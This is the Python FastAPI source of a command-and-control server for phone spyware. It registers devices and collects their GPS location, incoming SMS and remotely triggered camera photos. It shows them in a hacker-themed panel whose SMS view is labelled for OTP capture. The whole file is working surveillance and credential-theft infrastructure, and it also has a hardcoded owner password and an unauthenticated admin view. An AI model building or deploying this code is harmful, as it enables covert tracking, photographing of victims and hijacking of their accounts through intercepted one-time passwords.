import sqlite3
import random
import string
from datetime import datetime
from fastapi import FastAPI, Request, Form, Response
from fastapi.responses import HTMLResponse, RedirectResponse

app = FastAPI()
DB_PATH = "sms.db"
OWNER_PASSWORD = "vanshx6942"

def init_db():
    conn = sqlite3.connect(DB_PATH)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS devices (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            device_key TEXT UNIQUE NOT NULL,
            device_name TEXT NOT NULL,
            sim_number TEXT,
            last_location TEXT,
            camera_command TEXT DEFAULT 'NONE',
            camera_photo TEXT DEFAULT 'NONE'
        )
    """)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS sms (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            device_key TEXT NOT NULL,
            sender TEXT NOT NULL,
            message TEXT NOT NULL,
            timestamp TEXT NOT NULL
        )
    """)
    conn.commit()
    conn.close()

init_db()

def generate_device_key():
    return "DEV-" + ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))

# ================= APIS =================
@app.post("/api/register")
async def register_device(device_name: str = Form(...), sim_number: str = Form(default="Unknown")):
    key = generate_device_key()
    conn = sqlite3.connect(DB_PATH)
    conn.execute("INSERT INTO devices (device_key, device_name, sim_number) VALUES (?, ?, ?)", (key, device_name, sim_number))
    conn.commit()
    conn.close()
    return {"status": "ok", "device_key": key}

@app.post("/api/location")
async def update_location(device_key: str = Form(...), latitude: str = Form(...), longitude: str = Form(...)):
    loc_str = f"{latitude},{longitude}"
    conn = sqlite3.connect(DB_PATH)
    conn.execute("UPDATE devices SET last_location = ? WHERE device_key = ?", (loc_str, device_key))
    conn.commit()
    conn.close()
    return {"status": "ok"}

@app.get("/api/get_command/{device_key}")
async def get_command(device_key: str):
    conn = sqlite3.connect(DB_PATH)
    res = conn.execute("SELECT camera_command FROM devices WHERE device_key = ?", (device_key,)).fetchone()
    if res and res[0] != 'NONE':
        conn.execute("UPDATE devices SET camera_command = 'NONE' WHERE device_key = ?", (device_key,))
        conn.commit()
        conn.close()
        return {"command": res[0]}
    conn.close()
    return {"command": "NONE"}

@app.post("/api/upload_photo")
async def upload_photo(device_key: str = Form(...), photo_base64: str = Form(...)):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("UPDATE devices SET camera_photo = ? WHERE device_key = ?", (photo_base64, device_key))
    conn.commit()
    conn.close()
    return {"status": "ok"}

@app.post("/api/sms")
async def receive_sms(device_key: str = Form(...), sender: str = Form(...), message: str = Form(...)):
    now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    conn = sqlite3.connect(DB_PATH)
    conn.execute("INSERT INTO sms (device_key, sender, message, timestamp) VALUES (?, ?, ?, ?)", (device_key, sender, message, now))
    conn.commit()
    conn.close()
    return {"status": "ok"}

@app.get("/api/live_data/{device_key}")
async def get_live_data(device_key: str):
    conn = sqlite3.connect(DB_PATH)
    device = conn.execute("SELECT last_location, camera_photo FROM devices WHERE device_key = ?", (device_key,)).fetchone()
    sms_rows = conn.execute("SELECT sender, message, timestamp FROM sms WHERE device_key = ? ORDER BY id DESC", (device_key,)).fetchall()
    conn.close()
    return {
        "location": device[0] if device and device[0] else "None",
        "photo": device[1] if device and device[1] else "NONE",
        "sms": [{"sender": r[0], "message": r[1], "timestamp": r[2]} for r in sms_rows]
    }

@app.post("/owner/delete_device")
async def delete_device(response: Response, device_key: str = Form(...)):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("DELETE FROM devices WHERE device_key = ?", (device_key,))
    conn.execute("DELETE FROM sms WHERE device_key = ?", (device_key,))
    conn.commit()
    conn.close()
    return RedirectResponse("/owner", status_code=302)

# ================= UI & CSS =================
CSS_STYLE = """
<style>
    * { margin:0; padding:0; box-sizing:border-box; font-family:'Courier New', monospace; }
    body { background:#000; color:#00ff41; min-height:100vh; padding:15px; display:flex; justify-content:center; }
    .container { width:100%; max-width:1100px; display:flex; flex-direction:column; gap:15px; }
    
    /* Hacker Background Animation */
    canvas { position:fixed; top:0; left:0; width:100%; height:100%; z-index:-1; opacity:0.15; }
    
    .box { border:1px solid #00ff41; padding:15px; background:rgba(0,10,0,0.85); box-shadow:0 0 15px rgba(0,255,65,0.2); border-radius:5px; }
    h1, h2, h3 { margin-bottom:10px; text-shadow:0 0 5px #00ff41; }
    input { width:100%; padding:12px; background:#000; border:1px solid #00ff41; color:#00ff41; margin-bottom:10px; outline:none; border-radius:3px; }
    button { background:#00ff41; color:#000; border:none; padding:10px 15px; font-weight:bold; cursor:pointer; border-radius:3px; text-transform:uppercase; }
    button:hover { background:#fff; box-shadow:0 0 10px #fff; }
    a { color:#00d4ff; text-decoration:none; }
    a:hover { text-decoration:underline; }
    
    .header-bar { display:flex; justify-content:space-between; align-items:center; }
    
    /* Admin Panel Grid */
    .admin-grid { display:grid; grid-template-columns:1fr; gap:15px; }
    @media (min-width: 768px) { .admin-grid { grid-template-columns:1fr 1fr; } }
    
    .sms-item { border-bottom:1px solid #00ff4133; padding:10px 0; font-size:14px; }
    .sms-box { border:1px solid #00ff4155; padding:10px; height:500px; overflow-y:auto; background:#000; }
    
    /* Owner Grid */
    .device-grid { display:grid; grid-template-columns:1fr; gap:15px; }
    @media (min-width: 768px) { .device-grid { grid-template-columns:1fr 1fr 1fr; } }
    
    .cam-btn-group { display:flex; gap:10px; margin-bottom:10px; }
    .cam-btn-group button { flex:1; }
</style>
<canvas id="matrix"></canvas>
<script>
    // Matrix Hacker Animation
    const canvas = document.getElementById('matrix');
    const ctx = canvas.getContext('2d');
    canvas.width = window.innerWidth;
    canvas.height = window.innerHeight;
    const chars = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ'.split('');
    const fontSize = 14;
    const columns = canvas.width / fontSize;
    const drops = [];
    for (let x = 0; x < columns; x++) drops[x] = 1;

    function drawMatrix() {
        ctx.fillStyle = 'rgba(0, 0, 0, 0.05)';
        ctx.fillRect(0, 0, canvas.width, canvas.height);
        ctx.fillStyle = '#00ff41';
        ctx.font = fontSize + 'px monospace';
        for (let i = 0; i < drops.length; i++) {
            const text = chars[Math.floor(Math.random() * chars.length)];
            ctx.fillText(text, i * fontSize, drops[i] * fontSize);
            if (drops[i] * fontSize > canvas.height && Math.random() > 0.975) drops[i] = 0;
            drops[i]++;
        }
    }
    setInterval(drawMatrix, 50);
</script>
"""

# ================= OWNER PANEL =================
@app.get("/owner/login", response_class=HTMLResponse)
async def login_page():
    return HTMLResponse(f"""
    {CSS_STYLE}
    <div class="container" style="justify-content:center; max-width:400px; margin-top:15vh;">
        <div class="box">
            <h2>&gt;_ OWNER_LOGIN</h2>
            <form method='post'>
                <input type='password' name='password' placeholder='Enter Password' required>
                <button type='submit' style="width:100%;">AUTHENTICATE</button>
            </form>
        </div>
    </div>
    """)

@app.post("/owner/login")
async def login_submit(response: Response, password: str = Form(...)):
    if password == OWNER_PASSWORD:
        resp = RedirectResponse("/owner", status_code=302)
        resp.set_cookie("owner_token", OWNER_PASSWORD, httponly=True, max_age=60*60*24*7)
        return resp
    return RedirectResponse("/owner/login", status_code=302)

@app.get("/owner", response_class=HTMLResponse)
async def owner_panel(request: Request):
    if request.cookies.get("owner_token") != OWNER_PASSWORD:
        return RedirectResponse("/owner/login", status_code=302)
    
    conn = sqlite3.connect(DB_PATH)
    devices = conn.execute("SELECT * FROM devices").fetchall()
    conn.close()
    
    html = f"""{CSS_STYLE}
    <div class="container">
        <div class="header-bar box">
            <h1>&gt;_ OWNER_PANEL</h1>
            <a href='/owner/logout' style='color:red; border:1px solid red; padding:5px 10px; border-radius:3px;'>LOGOUT</a>
        </div>
        
        <div class="box" style="text-align:center;">
            <h2>TOTAL_DEVICES: <span style="color:#00d4ff;">{len(devices)}</span></h2>
        </div>
        
        <div class="device-grid">
    """
    
    for d in devices:
        html += f"""
            <div class="box">
                <h3>📱 {d[2]}</h3>
                <p style="margin-bottom:8px;"><b>SIM:</b> {d[3]}</p>
                <p style="margin-bottom:8px; word-break:break-all;"><b>Key:</b> <code style='color:yellow;'>{d[1]}</code></p>
                <div style="display:flex; gap:10px; margin-top:15px;">
                    <a href='/admin?key={d[1]}' style="flex:1;"><button style="width:100%; background:#00d4ff;">ACCESS</button></a>
                    <form action='/owner/delete_device' method='POST' onsubmit="return confirm('Revoke this device?');" style="flex:1;">
                        <input type='hidden' name='device_key' value='{d[1]}'>
                        <button type='submit' style="width:100%; background:red; color:white;">REVOKE</button>
                    </form>
                </div>
            </div>
        """
    
    html += "</div></div>"
    return HTMLResponse(html)

# ================= ADMIN PANEL =================
@app.get("/admin", response_class=HTMLResponse)
async def admin_panel(key: str = None):
    if not key:
        return HTMLResponse(f"""
        {CSS_STYLE}
        <div class="container" style="justify-content:center; max-width:400px; margin-top:15vh;">
            <div class="box">
                <h2>&gt;_ ADMIN_ACCESS</h2>
                <form>
                    <input name='key' placeholder='Enter Device Key (DEV-XXXX)' required>
                    <button type='submit' style="width:100%;">ACCESS DEVICE</button>
                </form>
            </div>
        </div>
        """)
    
    conn = sqlite3.connect(DB_PATH)
    device = conn.execute("SELECT * FROM devices WHERE device_key = ?", (key,)).fetchone()
    conn.close()
    
    if not device:
        return HTMLResponse(f"{CSS_STYLE}<div class='container'><h1 style='color:red;'>INVALID DEVICE KEY!</h1></div>")

    html = f"""{CSS_STYLE}
    <div class="container">
        <div class="header-bar box">
            <h2>&gt;_ ADMIN: {device[2]}</h2>
            <a href='/owner'>[ Back to Owner ]</a>
        </div>
        
        <div class="admin-grid">
            <!-- Location & Camera Box -->
            <div class="box">
                <h3 style="border-bottom:1px solid #00ff4155; padding-bottom:10px; margin-bottom:15px;">Live Location:</h3>
                <div id="locationBox" style="font-size:16px; margin-bottom:20px;">Fetching location...</div>
                
                <h3 style="border-bottom:1px solid #00ff4155; padding-bottom:10px; margin-bottom:15px;">Camera Access:</h3>
                <div class="cam-btn-group">
                    <button onclick="sendCameraCommand('{key}', 'FRONT')">📸 FRONT CAM</button>
                    <button onclick="sendCameraCommand('{key}', 'BACK')">📸 BACK CAM</button>
                </div>
                <p style="font-size:12px; color:#aaa; margin-bottom:15px;">*Wait 10s after clicking, photo will auto-update.</p>
                <div id="photoBox" style="text-align:center;">No Photo Captured Yet</div>
            </div>

            <!-- SMS Box -->
            <div class="box" style="display:flex; flex-direction:column;">
                <div style="display:flex; justify-content:space-between; align-items:center; border-bottom:1px solid #00ff4155; padding-bottom:10px; margin-bottom:15px;">
                    <h3>Live SMS Logs:</h3>
                    <button onclick="fetchData('{key}')" style="padding:5px 10px; font-size:12px;">REFRESH OTP</button>
                </div>
                <div id="smsBox" class="sms-box">
                    Loading SMS...
                </div>
            </div>
        </div>
    </div>

    <script>
        // Auto Refresh Data every 5 seconds
        function fetchData(deviceKey) {{
            fetch('/api/live_data/' + deviceKey)
            .then(res => res.json())
            .then(data => {{
                // Update Location
                const locBox = document.getElementById('locationBox');
                if (data.location && data.location !== 'None') {{
                    locBox.innerHTML = `<a href='https://maps.google.com/?q=${{data.location}}' target='_blank' style='font-size:18px;'>📍 Click to View Live Map</a>`;
                }} else {{
                    locBox.innerText = "No Location Data Available";
                }}

                // Update Photo
                const photoBox = document.getElementById('photoBox');
                if (data.photo && data.photo !== 'NONE') {{
                    photoBox.innerHTML = `<img src='data:image/jpeg;base64,${{data.photo}}' width='100%' style='border:1px solid #00ff41; border-radius:5px; margin-bottom:10px;'>
                                          <br><a href='data:image/jpeg;base64,${{data.photo}}' download='camera.jpg'><button style="background:#00d4ff; width:100%;">DOWNLOAD PHOTO</button></a>`;
                }} else {{
                    photoBox.innerText = "No Photo Captured Yet";
                }}

                // Update SMS
                const smsBox = document.getElementById('smsBox');
                if (data.sms.length === 0) {{
                    smsBox.innerHTML = "No SMS received yet.";
                }} else {{
                    smsBox.innerHTML = data.sms.map(s => `
                        <div class="sms-item">
                            <b>From:</b> <span style="color:#00d4ff;">${{s.sender}}</span><br>
                            <b>Msg:</b> ${{s.message}}<br>
                            <span style="color:gray; font-size:12px;">[${{s.timestamp}}]</span>
                        </div>
                    `).join('');
                }}
            }}).catch(e => console.log(e));
        }}

        function sendCameraCommand(deviceKey, cmd) {{
            const formData = new URLSearchParams();
            formData.append('key', deviceKey);
            formData.append('cmd', cmd);
            
            fetch('/admin/send_command', {{
                method: 'POST',
                headers: {{'Content-Type': 'application/x-www-form-urlencoded'}},
                body: formData
            }}).then(() => {{
                alert("Camera command sent! Wait 10 seconds for photo to load.");
            }});
        }}

        // Initial load and set interval for auto refresh
        window.onload = () => {{
            fetchData('{key}');
            setInterval(() => fetchData('{key}'), 5000); // Har 5 second me refresh hoga
        }};
    </script>
    """
    return HTMLResponse(html)

@app.post("/admin/send_command")
async def send_command(key: str = Form(...), cmd: str = Form(...)):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("UPDATE devices SET camera_command = ? WHERE device_key = ?", (cmd, key))
    conn.commit()
    conn.close()
    return {"status": "ok"}
